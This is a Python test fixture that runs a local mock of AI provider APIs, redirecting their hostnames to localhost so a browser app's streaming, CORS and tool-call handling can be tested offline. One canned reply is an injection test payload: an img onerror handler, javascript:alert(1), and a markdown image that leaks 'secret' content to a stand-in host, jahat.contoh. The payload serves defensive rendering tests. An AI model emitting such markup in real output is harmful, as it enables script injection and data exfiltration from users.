"""Penyedia AI tiruan di komputer sendiri: alamat aslinya dibelokkan ke sini, jadi CSP, CORS, dan aliran jawabannya ikut teruji
tanpa kunci asli dan tanpa menghubungi siapa pun. Kunci yang benar: KUNCI."""

import json, ssl, subprocess, tempfile, threading, time, os, re
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

KUNCI = 'sk-ant-tiruan-0001'
HOST = ['api.anthropic.com', 'generativelanguage.googleapis.com', 'api.openai.com']
catat = []  # semua permintaan yang diterima: (host, alamat, isi)
MODEL = {
    'api.anthropic.com': ['claude-opus-5-6', 'claude-sonnet-5-6', 'claude-haiku-5-5', 'claude-lama-1'],
    'generativelanguage.googleapis.com': ['models/gemini-helium', 'models/gemini-embedding-9'],
    'api.openai.com': ['gpt-6.2-sol', 'gpt-6-luna', 'sora-9'],
}
LAMA = '\n\n'.join(f'Paragraf {i}. ' + 'Ini jawaban yang panjang sekali. ' * 6 for i in range(12))


def terakhir(d):
    """Pertanyaan terakhir, dan hasil alat sesudahnya."""
    p = d.get('messages') or d.get('input')
    tanya, hasil = '', []
    for m in p:
        if m.get('type') == 'function_call_output':
            hasil.append(m['output'])
        elif m.get('role') == 'tool':
            hasil.append(m['content'])
        elif m.get('role') == 'user' and isinstance(m['content'], list):
            hasil += [x['content'] for x in m['content']]
        elif m.get('role') == 'user':
            tanya, hasil = m['content'], []
    return tanya, hasil


def rencana(d):
    """-> (teks, alat, cara)"""
    t, h = terakhir(d)
    if '<corat>' in t:
        return 'Siapa yang paling butuh ini?\n\nIdemu bagus.', None, 'biasa'
    if 'merapikan catatan' in json.dumps(d.get('system') or d.get('instructions') or d['messages'][0]['content']):
        if 'PUTUS' in t:
            return 'Setengah', None, 'putus'
        if 'LAMBAT' in t:
            time.sleep(1.5)
        isi = re.search(r'<catatan>\n([\s\S]*)\n</catatan>', t).group(1)
        return ('Rapat' if 'PENDEK' in t else isi.replace('bsk', 'besok').replace('* ', '- ')), None, 'biasa'
    if h:
        n = re.search(r'\[(\d+)\] Catatan: Liburan', h[-1])
        m = re.search(r'\[(\d+)\] Check-in', h[-1])
        if 'Rancangannya' in h[-1]:
            return 'Sudah kusiapkan rancangannya.', None, 'biasa'
        if 'Tidak ketemu' in h[-1]:
            return 'Itu tidak ada di catatan yang bisa kubaca.', None, 'biasa'
        return (
            f'Kamu ke **Pantai Sanur** bersama Rani [{n.group(1) if n else 99}].'
            + (f'\n\nYang kamu syukuri:\n\n- sampai garis [{m.group(1)}]\n- nomor karangan [77]' if m else ''),
            None,
            'biasa',
        )
    if 'jahat' in t:
        return (
            '<img src=x onerror="document.title=1"> ![a](https://jahat.contoh/a.png?isi=rahasia) [klik](https://jahat.contoh) <b>x</b> javascript:alert(1)',
            None,
            'biasa',
        )
    if 'putus' in t:
        return 'Jawaban setengah', None, 'putus'
    if 'saldo' in t:
        return None, None, 'saldo'
    if 'sibuk' in t:
        return None, None, 'sibuk'
    if 'panjang' in t:
        return LAMA, None, 'pelan'
    if 'lama' in t:
        time.sleep(1.5)
    if 'jadikan' in t:
        return (
            '',
            ('usulkan_catatan', {'judul': 'Rencana minggu depan', 'isi': '- [ ] beli **tiket**\n- [ ] telepon ibu'}),
            'biasa',
        )
    if 'minggu ini' in t.lower():
        k = time.strftime('%Y-%m-%d')
        return '', ('lihat_hari', {'dari': k[:8] + '01', 'sampai': k}), 'biasa'
    return 'Sebentar, kucari dulu.', ('cari', {'kata': re.sub(r'^\(.*\)\n', '', t).strip('? ')}), 'biasa'


class Tiruan(BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'

    def log_message(self, *a):
        pass

    def kepala(self, kode, jenis='application/json', panjang=None):
        self.send_response(kode)
        self.send_header('access-control-allow-origin', '*')
        self.send_header('access-control-allow-headers', self.headers.get('access-control-request-headers') or '*')
        self.send_header('content-type', jenis)
        if panjang is None:
            self.send_header('connection', 'close')
            self.close_connection = True
        else:
            self.send_header('content-length', str(panjang))
        self.end_headers()

    def json(self, kode, d):
        b = json.dumps(d).encode()
        self.kepala(kode, panjang=len(b))
        self.wfile.write(b)

    def do_OPTIONS(self):
        self.kepala(204, panjang=0)

    def sah(self):
        return KUNCI in (self.headers.get('x-api-key') or self.headers.get('authorization') or '')

    def host(self):
        return self.headers['host'].split(':')[0]

    def do_GET(self):
        catat.append((self.host(), self.path, None))
        if self.sah():
            return self.json(200, {'data': [{'id': m} for m in MODEL[self.host()]]})
        if 'google' in self.host():
            return self.json(400, [{'error': {'code': 400, 'message': 'Please pass a valid API key.'}}])
        self.json(
            401,
            {
                'error': {
                    'type': 'authentication_error',
                    'message': 'invalid x-api-key ' + (self.headers.get('x-api-key') or ''),
                }
            },
        )

    def do_POST(self):
        d = json.loads(self.rfile.read(int(self.headers['content-length'])))
        catat.append((self.host(), self.path, d))
        if not self.sah():
            return self.json(401, {'error': {'type': 'authentication_error', 'message': 'x'}})
        teks, alat, cara = rencana(d)
        if cara == 'saldo':
            return self.json(
                400,
                {
                    'error': {
                        'type': 'invalid_request_error',
                        'message': 'Your credit balance is too low to access the API.',
                    }
                },
            )
        if cara == 'sibuk':
            return self.json(529, {'error': {'type': 'overloaded_error', 'message': 'Overloaded'}})
        self.kepala(200, 'text/event-stream')
        try:
            for i, e in enumerate(self.alir(teks, alat, cara)):
                self.wfile.write(('data: ' + (e if isinstance(e, str) else json.dumps(e)) + '\n\n').encode())
                self.wfile.flush()
                time.sleep(0.04 if cara == 'pelan' else 0.004)
        except OSError:
            catat.append((self.host(), 'DITUTUP', None))

    def alir(self, teks, alat, cara):
        kata = re.findall(r'\S+\s*|\s+', teks)
        h = self.host()
        n = str(time.time())
        if h == 'api.anthropic.com':
            yield {'type': 'message_start', 'message': {}}
            yield {
                'type': 'content_block_start',
                'index': 0,
                'content_block': {'type': 'thinking', 'thinking': '', 'signature': ''},
            }
            yield {'type': 'content_block_delta', 'index': 0, 'delta': {'type': 'signature_delta', 'signature': 'ttd'}}
            yield {'type': 'content_block_stop', 'index': 0}
            yield {'type': 'content_block_start', 'index': 1, 'content_block': {'type': 'text', 'text': ''}}
            for k in kata:
                yield {'type': 'content_block_delta', 'index': 1, 'delta': {'type': 'text_delta', 'text': k}}
            if cara == 'putus':
                return
            yield {'type': 'content_block_stop', 'index': 1}
            if alat:
                yield {
                    'type': 'content_block_start',
                    'index': 2,
                    'content_block': {'type': 'tool_use', 'id': 't' + n, 'name': alat[0], 'input': {}},
                }
                j = json.dumps(alat[1])
                yield {
                    'type': 'content_block_delta',
                    'index': 2,
                    'delta': {'type': 'input_json_delta', 'partial_json': j[:9]},
                }
                yield {
                    'type': 'content_block_delta',
                    'index': 2,
                    'delta': {'type': 'input_json_delta', 'partial_json': j[9:]},
                }
                yield {'type': 'content_block_stop', 'index': 2}
            yield {'type': 'message_delta', 'delta': {'stop_reason': 'tool_use' if alat else 'end_turn'}}
            yield {'type': 'message_stop'}
        elif h == 'api.openai.com':
            for k in kata:
                yield {'type': 'response.output_text.delta', 'delta': k}
            yield {
                'type': 'response.output_item.done',
                'output_index': 0,
                'item': {'type': 'reasoning', 'id': 'r', 'encrypted_content': 'z'},
            }
            yield {
                'type': 'response.output_item.done',
                'output_index': 1,
                'item': {'type': 'function_call', 'call_id': 'c' + n, 'name': alat[0], 'arguments': json.dumps(alat[1])}
                if alat
                else {'type': 'message', 'role': 'assistant', 'content': [{'type': 'output_text', 'text': teks}]},
            }
            yield {'type': 'response.completed', 'response': {}}
        else:
            for k in kata:
                yield {'choices': [{'delta': {'content': k}}]}
            if alat:
                yield {
                    'choices': [
                        {
                            'delta': {
                                'tool_calls': [
                                    {
                                        'index': 0,
                                        'id': 'g' + n,
                                        'function': {'name': alat[0], 'arguments': json.dumps(alat[1])},
                                        'extra_content': {'google': {'thought_signature': 'ttd'}},
                                    }
                                ]
                            }
                        }
                    ]
                }
            yield {'choices': [{'delta': {}, 'finish_reason': 'tool_calls' if alat else 'stop'}]}
            yield '[DONE]'


def tiru(route):
    """Untuk Safari dan Firefox, yang alamatnya tidak bisa dibelokkan: jawabannya diberikan sekaligus, tidak mengalir."""
    r = route.request
    k = {
        'access-control-allow-origin': '*',
        'access-control-allow-headers': '*, authorization, content-type, x-api-key, anthropic-version, anthropic-beta, anthropic-dangerous-direct-browser-access',
    }
    if r.method == 'OPTIONS':
        return route.fulfill(status=204, headers=k)
    if r.method == 'GET':
        return route.fulfill(status=200, headers=k, json={'data': [{'id': m} for m in MODEL['api.anthropic.com']]})
    d = json.loads(r.post_data)
    catat.append(('api.anthropic.com', r.url, d))
    s = object.__new__(Tiruan)
    s.headers = {'host': 'api.anthropic.com'}
    route.fulfill(
        status=200,
        headers={**k, 'content-type': 'text/event-stream'},
        body=''.join('data: ' + json.dumps(e) + '\n\n' for e in s.alir(*rencana(d))),
    )


def nyalakan():
    """-> argumen Chromium yang membelokkan alamat penyedia ke sini."""
    d = tempfile.mkdtemp()
    k, c = os.path.join(d, 'k.pem'), os.path.join(d, 'c.pem')
    subprocess.run(
        [
            'openssl',
            'req',
            '-x509',
            '-newkey',
            'rsa:2048',
            '-nodes',
            '-keyout',
            k,
            '-out',
            c,
            '-days',
            '2',
            '-subj',
            '/CN=tiruan',
        ],
        check=True,
        capture_output=True,
        env={**os.environ, 'MSYS_NO_PATHCONV': '1'},
    )
    s = ThreadingHTTPServer(('127.0.0.1', 0), Tiruan)
    s.daemon_threads = True
    x = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    x.load_cert_chain(c, k)
    s.socket = x.wrap_socket(s.socket, server_side=True)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return ['--host-resolver-rules=' + ', '.join(f'MAP {h}:443 127.0.0.1:{s.server_port}' for h in HOST)]
